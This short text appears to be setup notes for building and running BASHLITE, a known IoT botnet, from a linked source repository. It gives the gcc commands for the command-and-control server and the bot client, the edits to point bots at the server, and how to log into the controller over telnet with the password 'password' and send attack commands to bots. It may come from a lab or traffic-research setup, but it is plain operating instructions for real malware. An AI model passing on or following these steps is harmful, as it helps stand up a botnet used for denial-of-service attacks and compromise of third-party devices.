1. Bashlite:
Source code: https://github.com/hammerzeit/BASHLITE.git
* on the server side:
>   gcc -pthread -o server server.c
>   ./server 6667 10
* on the client side:
>   adjust line 72 of client.c to the IP address of your server;
>   adjust line 1879 of client.c to: return ”UNKN”:
>   gcc -o client client.c
>   ./client
* If you want to send commands to the bot:
>   login to the C&C server through Telnet with “password” as password: telnet your_ip_address 8888
>   send attack commands to the bots (for example: ! GETLOCALIP)


